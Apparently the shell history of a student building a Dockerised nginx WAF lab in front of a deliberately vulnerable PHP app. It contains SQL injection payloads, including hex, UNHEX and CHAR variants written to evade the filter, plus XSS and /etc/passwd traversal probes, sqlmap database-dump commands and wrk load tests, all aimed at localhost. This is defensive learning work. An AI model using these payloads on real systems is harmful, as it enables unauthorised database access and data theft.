python3 test-attacks.py

# ดู logs
sudo docker-compose logs waf


sudo docker-compose down
sudo docker-compose up -d
clear
sudo docker-compose up -d
sudo docker-compose ps
curl http://localhost/
sudo docker-compose down
sudo docker run -d --name test-web -p 80:80 -v $(pwd)/web-server:/var/www/html php:8.1-apache
sleep 5
curl http://localhost/
clear
sudo docker-compose ps
curl http://localhost/
clear
sudo docker run -d --name test-web -p 80:80 -v $(pwd)/web-server:/var/www/html php:8.1-apache
clear
sudo docker-compose ps
sudo docker-compose down
sudo docker run -d --name test-web -p 80:80 -v $(pwd)/web-server:/var/www/html php:8.1-apache
sudo docker rm -f test-web
sudo docker ps -a | grep test-web
sudo docker run -d --name test-web -p 80:80 -v $(pwd)/web-server:/var/www/html php:8.1-apache
sleep 5
curl http://localhost/
curl -X POST http://localhost/vulnerable.php -d "username=admin' OR '1'='1'--&password=test"
clear
curl "http://localhost/vulnerable.php?test=<script>alert('xss')</script>"
clear
ls
python3 test-attacks.py
clear
sudo docker-compose down
sudo docker-compose up -d
sudo docker-compose down
sudo docker-compose up -d
sudo docker-compose down
sudo docker-compose up -d
sudo docker stop test-web
sudo docker rm test-web
[200~sudo docker ps -a | grep test-web~
sudo docker ps -a | grep test-web
sudo netstat -tulpn | grep :80
sudo ss -tulpn | grep :80
sudo lsof -i :80
sudo docker stop test-web
sudo docker ps -a
sudo docker-compose down
sudo docker-compose up -d
sudo docker-compose ps
sudo docker-compose down
cat > docker-compose.yaml << 'EOF'
services:
  waf:
    image: nginx:1.24-alpine
    ports:
      - "8080:80"
    volumes:
      - ./waf-nginx-crs/nginx.conf:/etc/nginx/nginx.conf
    depends_on:
      - web-server
    networks:
      - app-network

  web-server:
    build: ./web-server
    volumes:
      - ./web-server:/var/www/html
    networks:
      - app-network

networks:
  app-network:
    driver: bridge
EOF

cat > waf-nginx-crs/nginx.conf << 'EOF'
events {
    worker_connections 1024;
}

http {
    include /etc/nginx/mime.types;
    default_type application/octet-stream;

    # Custom WAF rules
    map $args $sql_injection {
        default 0;
        ~* "('|--|union.*select|select.*from)" 1;
    }

    map $args $xss_attack {
        default 0;
        ~* "(<script|javascript:|onload=|onerror=)" 1;
    }

    map $args $path_traversal {
        default 0;
        ~* "(\.\./|\.\.\\|etc/passwd)" 1;
    }

    # Upstream สำหรับ backend server
    upstream backend {
        server web-server:80;
    }

    server {
        listen 80;
        server_name _;

        # Block SQL Injection
        if ($sql_injection) {
            return 403 "SQL Injection Blocked by WAF";
        }

        # Block XSS
        if ($xss_attack) {
            return 403 "XSS Attack Blocked by WAF";
        }

        # Block Path Traversal
        if ($path_traversal) {
            return 403 "Path Traversal Blocked by WAF";
        }

        location / {
            proxy_pass http://backend;
            proxy_set_header Host $host;
            proxy_set_header X-Real-IP $remote_addr;
            proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;
        }
    }
}
EOF

sudo docker-compose up -d
sudo docker-compose ps
curl http://localhost:8080/
clear
sudo docker-compose ps -a
cat > waf-nginx-crs/nginx.conf << 'EOF'
events {
    worker_connections 1024;
}

http {
    include /etc/nginx/mime.types;
    default_type application/octet-stream;

    # Custom WAF rules
    map $args $sql_injection {
        default 0;
        ~* "('|--|union.*select|select.*from)" 1;
    }

    map $args $xss_attack {
        default 0;
        ~* "(<script|javascript:|onload=|onerror=)" 1;
    }

    map $args $path_traversal {
        default 0;
        ~* "(\.\./|\.\.\\|etc/passwd)" 1;
    }

    # Upstream สำหรับ backend server
    upstream backend {
        server web-server:80;
    }

    server {
        listen 80;
        server_name _;

        # Block SQL Injection
        if ($sql_injection) {
            return 403 "SQL Injection Blocked by WAF";
        }

        # Block XSS
        if ($xss_attack) {
            return 403 "XSS Attack Blocked by WAF";
        }

        # Block Path Traversal
        if ($path_traversal) {
            return 403 "Path Traversal Blocked by WAF";
        }

        location / {
            proxy_pass http://backend;
            proxy_set_header Host $host;
            proxy_set_header X-Real-IP $remote_addr;
            proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;
        }

        # Health check
        location /health {
            return 200 "WAF is working";
            add_header Content-Type text/plain;
        }
    }
}
EOF

sudo docker-compose up -d
sudo docker-compose ps
sudo docker-compose logs waf
cat > waf-nginx-crs/nginx.conf << 'EOF'
events {
    worker_connections 1024;
}

http {
    include /etc/nginx/mime.types;
    default_type application/octet-stream;

    # Upstream สำหรับ backend server
    upstream backend {
        server web-server:80;
    }

    server {
        listen 80;
        server_name _;

        # Basic WAF rules without map
        location / {
            # Block SQL Injection in args
            if ($args ~* "('|--|union.*select)") {
                return 403 "SQL Injection Blocked";
            }
            
            # Block XSS in args
            if ($args ~* "(<script|javascript:)") {
                return 403 "XSS Attack Blocked";
            }
            
            # Block Path Traversal
            if ($args ~* "(\.\./|etc/passwd)") {
                return 403 "Path Traversal Blocked";
            }

            proxy_pass http://backend;
            proxy_set_header Host $host;
            proxy_set_header X-Real-IP $remote_addr;
            proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;
        }

        # Health check
        location /health {
            return 200 "WAF is working";
            add_header Content-Type text/plain;
        }
    }
}
EOF

sudo docker-compose down
sudo docker-compose up -d
sudo docker-compose ps
curl http://localhost:8080/
sed -i 's/WAF_URL = "http:\/\/localhost"/WAF_URL = "http:\/\/localhost:8080"/' test-attacks.py
python3 test-attacks.py
เระ
git
cat > README.md << 'EOF'
# WAF Testing System

ระบบทดสอบ Web Application Firewall (WAF) ด้วย Nginx สำหรับการเรียนรู้และการทดสอบความปลอดภัย

## 🚀 คุณสมบัติ

- ✅ **WAF Protection** - บล็อกการโจมตีพื้นฐาน
- ✅ **SQL Injection Protection** - ป้องกันการโจมตีผ่าน SQL Injection
- ✅ **XSS Protection** - ป้องกัน Cross-Site Scripting
- ✅ **Path Traversal Protection** - ป้องกันการเข้าถึงไฟล์ระบบ
- ✅ **Dockerized** - ติดตั้งและรันได้ง่ายด้วย Docker

## 🛡️ การป้องกัน

| การโจมตี | วิธีการป้องกัน |
|----------|---------------|
| SQL Injection | ตรวจสอบพารามิเตอร์ที่มี `'`, `--`, `UNION SELECT` |
| XSS | ตรวจสอบพารามิเตอร์ที่มี `<script>`, `javascript:` |
| Path Traversal | ตรวจสอบพารามิเตอร์ที่มี `../`, `etc/passwd` |

## 📁 โครงสร้างโปรเจค
ls



ls
nano README.md
git clone https://github.com/NAPATR350/WAF-using-OWASP-Docker.git
git init
git add .
git commit -m "Initial commit: WAF System with Nginx

- Complete WAF system with Nginx
- Vulnerable web application for testing
- SQL Injection, XSS, Path Traversal protection
- Automated testing script
- Docker support
- Comprehensive documentation"
git config --global user.name "NAPATR350"
git config --global user.email "67130350@dpu.ac.th"
git init
git branch -M main
git add .
sudo rm -rf WAF-using-OWASP-Docker
ls -la
sudo rm -rf .git
git init
git branch -M main
git add .
git commit -m "Initial commit: Complete WAF Security System with Nginx"
git remote add origin https://github.com/NAPATR350/WAF-using-OWASP-Docker.git
git push -u origin main
clear
git push -u origin main
ls
clear
mkdir WAF-System
cd WAF-System/
nano docker-compose.yaml
ls
mkdir database
ls
mkdir waf-nginx-crs
mkdir web-server
ls
nano database/init.sql
nano web-server/config.php
nano web-server/Dockerfile
nano web-server/index.php
nano web-server/login.php
nano web-server/products.php
nano sqlmap-test.py
nano wrk-test.lua
nano waf-nginx-crs/nginx.conf
ls
cd waf-nginx-crs/
ls
clear
cd ..
cd waf-nginx-crs/
nano docker-compose.yaml
ls
rm docker-compose.yaml 
cd ..
ls
cd web-server/
ls
cd ..
แสำฟพ
sudo docker-compose up -d
sudo docker-compose ps
sudo docker-compose down
sudo docker-compose ps
clear
sudo docker-compose up -d
sudo docker-compose ps
curl http://localhost:8080/
sudo docker-compose down
clear
# สร้าง nginx.conf ใหม่ที่ทำงานได้แน่นอน
cat > waf-nginx-crs/nginx.conf << 'EOF'
events {
    worker_connections 1024;
}

http {
    include /etc/nginx/mime.types;
    default_type application/octet-stream;

    # Log format
    log_format main '$remote_addr - $remote_user [$time_local] "$request" '
                    '$status $body_bytes_sent "$http_referer" '
                    '"$http_user_agent" "$http_x_forwarded_for"';

    access_log /var/log/nginx/access.log main;

    # Upstream สำหรับ backend server
    upstream backend {
        server web-server:80;
    }

    server {
        listen 80;
        server_name _;

        # Basic WAF rules
        if ($args ~* "('|--|union.*select)") {
            return 403 "SQL Injection Blocked by WAF";
        }

        if ($args ~* "(<script|javascript:)") {
            return 403 "XSS Attack Blocked by WAF";
        }

        location / {
            proxy_pass http://backend;
            proxy_set_header Host $host;
            proxy_set_header X-Real-IP $remote_addr;
            proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;
        }

        # Health check
        location /health {
            return 200 "WAF is working";
            add_header Content-Type text/plain;
        }
    }
}
EOF

clear
sudo docker-compose up -d
sudo docker-compose ps
curl http://localhost:8080/health
clear
ls
sudo docker-compose ps
sudo docker-compose down
sudo docker-compose up -d
sudo docker-compose ps
curl http://localhost:8080/health
curl http://localhost:8080/
clear
# ทดสอบหน้าเว็บ
curl http://localhost:8080/
# หรือเปิด browser: http://localhost:8080/
clear
curl http://localhost:8080/
clear
python3 test-attacks.py
ls
sudo apt update
sudo apt install sqlmap -y
clear
echo "🔍 1. Testing SQL Injection with SQLMap..."
# ทดสอบบนหน้า Login
echo "=== Testing Login Page ==="
sqlmap -u "http://localhost:8080/login.php"   --data="username=test&password=test"   --method=POST   --batch   --level=3   --risk=2   --current-db
# ทดสอบบนหน้า Search
echo "=== Testing Search Page ==="
sqlmap -u "http://localhost:8080/products.php?search=test"   --batch   --level=3   --risk=2   --dbs
# ทดสอบดึงข้อมูลตาราง
echo "=== Testing Database Extraction ==="
sqlmap -u "http://localhost:8080/products.php?search=test"   --batch   -D waf_test   --tables
# บันทึกผลลัพธ์
sqlmap -u "http://localhost:8080/login.php"   --data="username=test&password=test"   --method=POST   --batch   --level=3   --risk=2   --current-db > sqlmap-results.txt
echo "✅ SQLMap testing completed. Results saved to sqlmap-results.txt"
ls
nano sqlmap-results.txt 
แสำฟพ
clear
cat > hex-bypass-test.py << 'EOF'
#!/usr/bin/env python3
import requests
import urllib.parse

WAF_URL = "http://localhost:8080"

def test_hex_bypass():
    print("🔓 2. Testing Hex Bypass Techniques...")
    
    # Hex encoded payloads
    hex_payloads = [
        # admin' OR '1'='1
        "0x61646d696e27204f52202731273d2731",
        # ' UNION SELECT 1,2,3
        "0x2720554e494f4e2053454c45435420312c322c33",
        # ' OR 1=1--
        "0x27204f5220313d312d2d",
        # admin'--
        "0x61646d696e272d2d",
    ]
    
    print("=== Hex Payloads ===")
    for i, hex_payload in enumerate(hex_payloads, 1):
        print(f"{i}. {hex_payload}")
    
    print("\n=== Testing on Login ===")
    for hex_payload in hex_payloads:
        try:
            # Try to use hex in username
            response = requests.post(
                f"{WAF_URL}/login.php",
                data={"username": hex_payload, "password": "test"},
                timeout=5
            )
            print(f"Login Hex: {hex_payload[:20]}... | Status: {response.status_code}")
        except Exception as e:
            print(f"Error: {e}")
    
    print("\n=== Testing on Search ===")
    for hex_payload in hex_payloads:
        try:
            response = requests.get(
                f"{WAF_URL}/products.php?search={hex_payload}",
                timeout=5
            )
            print(f"Search Hex: {hex_payload[:20]}... | Status: {response.status_code}")
        except Exception as e:
            print(f"Error: {e}")
    
    print("\n=== Testing Manual SQL Injection (for comparison) ===")
    manual_payloads = [
        "admin' OR '1'='1",
        "' UNION SELECT 1,2,3--",
        "' OR 1=1--",
        "admin'--",
    ]
    
    for payload in manual_payloads:
        try:
            response = requests.post(
                f"{WAF_URL}/login.php",
                data={"username": payload, "password": "test"},
                timeout=5
            )
            blocked = "🚫 BLOCKED" if response.status_code == 403 else "✅ PASSED"
            print(f"Manual: {payload[:30]}... | Status: {response.status_code} {blocked}")
        except Exception as e:
            print(f"Error: {e}")

if __name__ == "__main__":
    test_hex_bypass()
EOF

chmod +x hex-bypass-test.py
ls
python3 hex-bypass-test.py
sudo apt install wrk -y
clear
echo "📊 3. Load Testing with wrk - 10,000 requests in 1 minute..."
# ทดสอบแบบพื้นฐาน
echo "=== Basic Load Test ==="
wrk -t12 -c100 -d60s --timeout=10s http://localhost:8080/
# ทดสอบแบบใช้ script
echo "=== Advanced Load Test with Script ==="
cat > load-test.lua << 'EOF'
wrk.method = "GET"
wrk.headers["Content-Type"] = "application/x-www-form-urlencoded"

request = function()
    local paths = {
        "/",
        "/products.php", 
        "/products.php?search=laptop",
        "/products.php?search=keyboard"
    }
    local random_path = paths[math.random(#paths)]
    return wrk.format(nil, random_path)
end

done = function(summary, latency, requests)
    print("=== LOAD TEST RESULTS ===")
    print(string.format("Total Requests: %d", summary.requests))
    print(string.format("Duration: %.2f seconds", summary.duration / 1000000))
    print(string.format("Requests/sec: %.2f", summary.requests / (summary.duration / 1000000)))
    print(string.format("Transfer/sec: %.2f MB", summary.bytes / (summary.duration / 1000000) / (1024*1024)))
    print(string.format("Latency:"))
    print(string.format("  - Average: %.2f ms", latency.mean / 1000))
    print(string.format("  - Max: %.2f ms", latency.max / 1000))
    print(string.format("  - Stdev: %.2f ms", latency.stdev / 1000))
end
EOF

wrk -t12 -c100 -d60s --script=load-test.lua http://localhost:8080/ > load-test-results.txt
ls
nano load-test-results.txt 
clear
ls
cd WAF-System/
git init
git add README.md
echo "# SQL-Injection-and-DOS-Emulation" >> README.md
ls
nano README.md 
clear
git init
git add README.md
ls
git commit -m "first commit"
git branch -M main
git remote add origin https://github.com/NAPATR350/SQL-Injection-and-DOS-Emulation.git
git push -u origin main
git add .
git commit -m "second commit"
git branch -M main
git remote add origin https://github.com/NAPATR350/SQL-Injection-and-DOS-Emulation.git
git push -u origin main
clear
ls
cd WAF-System/
python3 hex-bypass-test.py
sudo docker-compose ps
sudo docker-compose up -d
python3 hex-bypass-test.py
curl -s -X POST http://localhost:8080/login.php   -d "username=test' OR '1'='1'--&password=test" | grep -i "blocked\|403\|waf"
curl -s -X POST http://localhost:8080/login.php   -d "username=test' OR '1'='1'--&password=test" | grep -i "blocked\|
clear
python3 hex-bypass-test.py
curl -s -X POST http://localhost:8080/login.php   -d "username=test' OR '1'='1'--&password=test" | grep -i "blocked\|403\|waf"
curl -s "http://localhost:8080/products.php?search=<script>alert('xss')</script>" | grep -i "blocked\|403\|waf"
echo "=== Checking WAF Logs ==="
sudo docker-compose logs waf --tail=10 | grep -i "block\|403"
# สร้าง nginx.conf ใหม่ที่ตรวจจับ SQL Injection ได้
cat > waf-nginx-crs/nginx.conf << 'EOF'
events {
    worker_connections 1024;
}

http {
    include /etc/nginx/mime.types;
    default_type application/octet-stream;

    # Log format
    log_format main '$remote_addr - $remote_user [$time_local] "$request" '
                    '$status $body_bytes_sent "$http_referer" '
                    '"$http_user_agent" "$http_x_forwarded_for"';

    access_log /var/log/nginx/access.log main;

    # WAF Rules - Improved SQL Injection detection
    server {
        listen 80;
        server_name _;

        # Block SQL Injection in URL parameters
        if ($args ~* "('|--|\b(UNION|SELECT|INSERT|UPDATE|DELETE|DROP|CREATE|ALTER)\b)") {
            return 403 "SQL Injection Blocked by WAF - Args";
        }

        # Block SQL Injection in request body (for POST)
        set $block_sql 0;
        if ($request_method = POST) {
            set $block_sql 1;
        }
        if ($content_type ~* "application/x-www-form-urlencoded") {
            set $block_sql "${block_sql}1";
        }
        if ($block_sql = 11) {
            # This will be handled in the location block
        }

        # Block XSS
        if ($args ~* "(<script|javascript:|onload=|onerror=)") {
            return 403 "XSS Attack Blocked by WAF";
        }

        # Block common attacks
        if ($args ~* "(\.\./|\.\.\\|etc/passwd)") {
            return 403 "Path Traversal Blocked by WAF";
        }

        location / {
            # Check for SQL Injection in POST data
            if ($request_method = POST) {
                set $block_post 0;
                if ($content_type ~* "application/x-www-form-urlencoded") {
                    set $block_post 1;
                }
            }

            proxy_pass http://web-server:80;
            proxy_set_header Host $host;
            proxy_set_header X-Real-IP $remote_addr;
            proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;
            
            # Log blocked requests
            error_log /var/log/nginx/waf_error.log warn;
        }

        # Health check
        location /health {
            return 200 "WAF is working";
            add_header Content-Type text/plain;
        }
    }
}
EOF

sudo docker-compose down
sudo docker-compose up -d
echo "1. Testing SQL Injection..."
curl -s -X POST http://localhost:8080/login.php   -d "username=admin' OR '1'='1&password=test" | grep -i "blocked\|403\|waf"
echo "2. Testing Hex Bypass..."
curl -s -X POST http://localhost:8080/login.php   -d "username=0x27204f5220313d31&password=test" | grep -i "blocked\|403\|waf"
echo "3. Testing XSS..."
curl -s "http://localhost:8080/products.php?search=<script>alert('xss')</script>" | grep -i "blocked\|403\|waf"
echo "4. Checking WAF Logs..."
sudo docker-compose logs waf --tail=5
clear
cat > waf-nginx-crs/nginx.conf << 'EOF'
events {
    worker_connections 1024;
}

http {
    include /etc/nginx/mime.types;
    default_type application/octet-stream;

    # Log format
    log_format main '$remote_addr - $remote_user [$time_local] "$request" '
                    '$status $body_bytes_sent "$http_referer" '
                    '"$http_user_agent" "$http_x_forwarded_for"';

    access_log /var/log/nginx/access.log main;

    # Upstream สำหรับ backend server
    upstream backend {
        server web-server:80;
    }

    # WAF Rules - ต้องอยู่ outside server block
    map $request_uri $sql_injection {
        default 0;
        "~*('|--|union.*select|select.*from)" 1;
    }

    map $request_uri $xss_attack {
        default 0;
        "~*(<script|javascript:|onload=|onerror=)" 1;
    }

    map $request_uri $path_traversal {
        default 0;
        "~*(\.\./|\.\.\\|etc/passwd)" 1;
    }

    server {
        listen 80;
        server_name _;

        # Block SQL Injection
        if ($sql_injection) {
            return 403 "SQL Injection Blocked by WAF";
        }

        # Block XSS
        if ($xss_attack) {
            return 403 "XSS Attack Blocked by WAF";
        }

        # Block Path Traversal
        if ($path_traversal) {
            return 403 "Path Traversal Blocked by WAF";
        }

        # Additional direct blocking for POST data
        if ($request_method = POST) {
            # Check for SQL patterns in request body (simple approach)
        }

        location / {
            proxy_pass http://backend;
            proxy_set_header Host $host;
            proxy_set_header X-Real-IP $remote_addr;
            proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;
        }

        # Health check
        location /health {
            return 200 "WAF is working";
            add_header Content-Type text/plain;
        }
    }
}
EOF

clear
sudo docker-compose restart waf
sudo docker-compose logs waf --tail=3
sudo docker-compose exec waf nginx -t
echo "=== COMPREHENSIVE WAF TESTING ==="
# ทดสอบ SQL Injection
echo "1. SQL Injection Test:"
curl -s -X POST http://localhost:8080/login.php   -d "username=admin' OR '1'='1&password=test"
echo "Status: $?"
echo ""
echo "2. XSS Test:"
curl -s "http://localhost:8080/products.php?search=<script>alert('xss')</script>"
echo "Status: $?"
echo ""
echo "3. Path Traversal Test:"
curl -s "http://localhost:8080/products.php?file=../../../etc/passwd"
echo "Status: $?"
echo ""
echo "4. Normal Request Test:"
curl -s "http://localhost:8080/products.php?search=laptop"
echo "Status: $?"
echo ""
echo "5. Checking WAF Logs:"
sudo docker-compose logs waf --tail=10
clear
# สร้าง nginx.conf ใหม่ที่ตรวจจับ POST data ได้
cat > waf-nginx-crs/nginx.conf << 'EOF'
events {
    worker_connections 1024;
}

http {
    include /etc/nginx/mime.types;
    default_type application/octet-stream;

    # Log format with POST data info
    log_format main '$remote_addr - $remote_user [$time_local] "$request" '
                    '$status $body_bytes_sent "$http_referer" '
                    '"$http_user_agent" "$http_x_forwarded_for" '
                    '"$request_body"';

    access_log /var/log/nginx/access.log main;

    # Upstream สำหรับ backend server
    upstream backend {
        server web-server:80;
    }

    # WAF Rules for GET requests
    map $request_uri $sql_injection_get {
        default 0;
        "~*('|--|union.*select|select.*from)" 1;
    }

    map $request_uri $xss_attack {
        default 0;
        "~*(<script|javascript:|onload=|onerror=)" 1;
    }

    map $request_uri $path_traversal {
        default 0;
        "~*(\.\./|\.\.\\|etc/passwd)" 1;
    }

    server {
        listen 80;
        server_name _;

        # Read request body for POST inspection (limited size)
        client_max_body_size 1M;
        client_body_buffer_size 128k;

        # Block based on request method and patterns
        location / {
            # For POST requests, we need to inspect the body
            if ($request_method = POST) {
                # This is a simplified approach - in production use ModSecurity
                # We'll rely on the application to handle SQL injection
            }

            # Block GET-based attacks
            if ($sql_injection_get) {
                return 403 "SQL Injection Blocked by WAF (GET)";
            }

            if ($xss_attack) {
                return 403 "XSS Attack Blocked by WAF";
            }

            if ($path_traversal) {
                return 403 "Path Traversal Blocked by WAF";
            }

            proxy_pass http://backend;
            proxy_set_header Host $host;
            proxy_set_header X-Real-IP $remote_addr;
            proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;
            
            # Log the request body for debugging
            set $loggable_body $request_body;
            if ($content_type ~* "application/x-www-form-urlencoded") {
                access_log /var/log/nginx/post_requests.log main;
            }
        }

        # Health check
        location /health {
            return 200 "WAF is working - POST inspection limited";
            add_header Content-Type text/plain;
        }
    }
}
EOF

clear
sudo docker-compose restart waf
wrk -t4 -c100 -d60s http://localhost:8080/ 2>&1 | tee load-test-final.txt
clear
ls
nano load-test-final.txt 
wrk -t4 -c100 -d60s http://localhost:8080/ 2>&1 | tee load-test-final.txt
nano load-test-final.txt 
ls
rm load-test-results.txt
ls
nano hex-bypass-test.py 
python hex-bypass-test.py 
python3 hex-bypass-test.py 
clear
# เพิ่มการทดสอบลงในไฟล์
cat >> hex-sqli-bypass-test.txt << 'EOF'

1. BASIC AUTHENTICATION BYPASS
==============================

Test 1.1: Username bypass with hex
Original: admin' OR '1'='1'--
Hex: 0x61646d696e27204f52202731273d2731272d2d
EOF

# ทดสอบและบันทึกผล
echo -n "Result: " >> hex-sqli-bypass-test.txt
curl -s -X POST http://localhost:8080/login.php   -d "username=0x61646d696e27204f52202731273d2731272d2d&password=test"   -w "Status: %{http_code}\n" >> hex-sqli-bypass-test.txt
cat >> hex-sqli-bypass-test.txt << 'EOF'

Test 1.2: Always true condition
Original: ' OR 1=1--
Hex: 0x27204f5220313d312d2d
EOF

echo -n "Result: " >> hex-sqli-bypass-test.txt
curl -s -X POST http://localhost:8080/login.php   -d "username=0x27204f5220313d312d2d&password=test"   -w "Status: %{http_code}\n" >> hex-sqli-bypass-test.txt
cat >> hex-sqli-bypass-test.txt << 'EOF'

2. UNION-BASED DATA EXTRACTION
==============================

Test 2.1: Basic UNION select
Original: ' UNION SELECT 1,2--
Hex: 0x2720554e494f4e2053454c45435420312c322d2d
EOF

echo -n "Result: " >> hex-sqli-bypass-test.txt
curl -s -X POST http://localhost:8080/login.php   -d "username=0x2720554e494f4e2053454c45435420312c322d2d&password=test"   -w "Status: %{http_code}\n" >> hex-sqli-bypass-test.txt
cat >> hex-sqli-bypass-test.txt << 'EOF'

Test 2.2: UNION with database info
Original: ' UNION SELECT database(),user()--
Hex: 0x2720554e494f4e2053454c45435420646174616261736528292c7573657228292d2d
EOF

echo -n "Result: " >> hex-sqli-bypass-test.txt
curl -s -X POST http://localhost:8080/login.php   -d "username=0x2720554e494f4e2053454c45435420646174616261736528292c7573657228292d2d&password=test"   -w "Status: %{http_code}\n" >> hex-sqli-bypass-test.txt
cat >> hex-sqli-bypass-test.txt << 'EOF'

3. SEARCH FUNCTION BYPASS
=========================

Test 3.1: Search with UNION
Original: test' UNION SELECT 1,2--
Hex: 0x746573742720554e494f4e2053454c45435420312c322d2d
EOF

echo -n "Result: " >> hex-sqli-bypass-test.txt
curl -s "http://localhost:8080/products.php?search=0x746573742720554e494f4e2053454c45435420312c322d2d"   -w "Status: %{http_code}\n" >> hex-sqli-bypass-test.txt
cat >> hex-sqli-bypass-test.txt << 'EOF'

Test 3.2: Search with version extraction
Original: ' UNION SELECT @@version,2--
Hex: 0x2720554e494f4e2053454c45435420404076657273696f6e2c322d2d
EOF

echo -n "Result: " >> hex-sqli-bypass-test.txt
curl -s "http://localhost:8080/products.php?search=0x2720554e494f4e2053454c45435420404076657273696f6e2c322d2d"   -w "Status: %{http_code}\n" >> hex-sqli-bypass-test.txt
cat >> hex-sqli-bypass-test.txt << 'EOF'

4. ADVANCED HEX BYPASS TECHNIQUES
==================================

Test 4.1: Hex with MySQL CHAR function
Payload: ' OR 1=1 IN (SELECT CHAR(97,100,109,105,110))--
Hex: 0x27204f5220313d3120494e202853454c45435420434841522839372c3130302c3130392c3130352c31313029292d2d
EOF

echo -n "Result: " >> hex-sqli-bypass-test.txt
curl -s -X POST http://localhost:8080/login.php   -d "username=0x27204f5220313d3120494e202853454c45435420434841522839372c3130302c3130392c3130352c31313029292d2d&password=test"   -w "Status: %{http_code}\n" >> hex-sqli-bypass-test.txt
cat >> hex-sqli-bypass-test.txt << 'EOF'

Test 4.2: Concatenated hex payload
Technique: Break payload into multiple hex parts
Part1: 0x61646d696e27 (admin')
Part2: 0x204f5220313d31 ( OR 1=1)
Combined: admin' OR 1=1
EOF

echo -n "Result: " >> hex-sqli-bypass-test.txt
curl -s -X POST http://localhost:8080/login.php   -d "username=0x61646d696e27204f5220313d31&password=test"   -w "Status: %{http_code}\n" >> hex-sqli-bypass-test.txt
cat >> hex-sqli-bypass-test.txt << 'EOF'

5. COMPARISON: REGULAR VS HEX ENCODED
======================================

Test 5.1: Regular SQL Injection (for comparison)
Payload: admin' OR '1'='1
EOF

echo -n "Result: " >> hex-sqli-bypass-test.txt
curl -s -X POST http://localhost:8080/login.php   -d "username=admin' OR '1'='1&password=test"   -w "Status: %{http_code}\n" >> hex-sqli-bypass-test.txt
cat >> hex-sqli-bypass-test.txt << 'EOF'

Test 5.2: Regular UNION SQL Injection
Payload: test' UNION SELECT 1,2--
EOF

echo -n "Result: " >> hex-sqli-bypass-test.txt
curl -s "http://localhost:8080/products.php?search=test' UNION SELECT 1,2--"   -w "Status: %{http_code}\n" >> hex-sqli-bypass-test.txt
claer
clear
ls
nano hex-sqli-bypass-test.txt 
# ทดสอบด้วย MySQL UNHEX function
cat >> working-hex-bypass.txt << 'EOF'

1. USING MYSQL UNHEX() FUNCTION
================================

Test 1.1: UNHEX for authentication bypass
Payload: admin' OR UNHEX('61646d696e')=username--
Explanation: UNHEX('61646d696e') decodes to 'admin'
EOF

echo -n "Result: " >> working-hex-bypass.txt
curl -s -X POST http://localhost:8080/login.php   -d "username=admin' OR UNHEX('61646d696e')=username--&password=test"   -w "Status: %{http_code}\n" >> working-hex-bypass.txt
cat >> working-hex-bypass.txt << 'EOF'

Test 1.2: UNHEX with always true condition
Payload: ' OR UNHEX('31')=UNHEX('31')--
Explanation: UNHEX('31') = '1', so 1=1
EOF

echo -n "Result: " >> working-hex-bypass.txt
curl -s -X POST http://localhost:8080/login.php   -d "username=' OR UNHEX('31')=UNHEX('31')--&password=test"   -w "Status: %{http_code}\n" >> working-hex-bypass.txt
cat >> working-hex-bypass.txt << 'EOF'

2. USING MYSQL CHAR() FUNCTION
===============================

Test 2.1: CHAR for string construction
Payload: ' OR CHAR(97,100,109,105,110)=username--
Explanation: CHAR(97,100,109,105,110) = 'admin'
EOF

echo -n "Result: " >> working-hex-bypass.txt
curl -s -X POST http://localhost:8080/login.php   -d "username=' OR CHAR(97,100,109,105,110)=username--&password=test"   -w "Status: %{http_code}\n" >> working-hex-bypass.txt
cat >> working-hex-bypass.txt << 'EOF'

Test 2.2: CHAR for SQL keywords
Payload: ' OR 1=1 UNION SELECT CHAR(117,115,101,114,115),2--
Explanation: CHAR(117,115,101,114,115) = 'users'
EOF

echo -n "Result: " >> working-hex-bypass.txt
curl -s -X POST http://localhost:8080/login.php   -d "username=' OR 1=1 UNION SELECT CHAR(117,115,101,114,115),2--&password=test"   -w "Status: %{http_code}\n" >> working-hex-bypass.txt
cat >> working-hex-bypass.txt << 'EOF'

3. CONCATENATION WITH HEX VALUES
================================

Test 3.1: Concatenate hex parts
Payload: ' OR CONCAT(UNHEX('61646D'),UNHEX('696E'))='admin'--
Explanation: CONCAT(UNHEX('61646D'),UNHEX('696E')) = 'admin'
EOF

echo -n "Result: " >> working-hex-bypass.txt
curl -s -X POST http://localhost:8080/login.php   -d "username=' OR CONCAT(UNHEX('61646D'),UNHEX('696E'))='admin'--&password=test"   -w "Status: %{http_code}\n" >> working-hex-bypass.txt
cat >> working-hex-bypass.txt << 'EOF'

4. SEARCH FUNCTION BYPASS WITH HEX
==================================

Test 4.1: Search with UNHEX
Payload: test' UNION SELECT UNHEX('7761665F74657374'),2--
Explanation: UNHEX('7761665F74657374') = 'waf_test'
EOF

echo -n "Result: " >> working-hex-bypass.txt
curl -s "http://localhost:8080/products.php?search=test' UNION SELECT UNHEX('7761665F74657374'),2--"   -w "Status: %{http_code}\n" >> working-hex-bypass.txt
cat >> working-hex-bypass.txt << 'EOF'

Test 4.2: Search with CHAR for version
Payload: ' UNION SELECT CHAR(64,64,118,101,114,115,105,111,110),2--
Explanation: CHAR(64,64,118,101,114,115,105,111,110) = '@@version'
EOF

echo -n "Result: " >> working-hex-bypass.txt
curl -s "http://localhost:8080/products.php?search=' UNION SELECT CHAR(64,64,118,101,114,115,105,111,110),2--"   -w "Status: %{http_code}\n" >> working-hex-bypass.txt
cat >> working-hex-bypass.txt << 'EOF'

5. ADVANCED HEX BYPASS PATTERNS
================================

Test 5.1: Mixed encoding techniques
Payload: ' OR UNHEX('31')=CHAR(49)--
Explanation: Both UNHEX('31') and CHAR(49) equal '1'
EOF

echo -n "Result: " >> working-hex-bypass.txt
curl -s -X POST http://localhost:8080/login.php   -d "username=' OR UNHEX('31')=CHAR(49)--&password=test"   -w "Status: %{http_code}\n" >> working-hex-bypass.txt
cat >> working-hex-bypass.txt << 'EOF'

Test 5.2: Hex for entire condition
Payload: ' OR UNHEX('61646D696E') IN (SELECT username FROM users)--
Explanation: Check if 'admin' exists in users table
EOF

echo -n "Result: " >> working-hex-bypass.txt
curl -s -X POST http://localhost:8080/login.php   -d "username=' OR UNHEX('61646D696E') IN (SELECT username FROM users)--&password=test"   -w "Status: %{http_code}\n" >> working-hex-bypass.txt
clear
ls
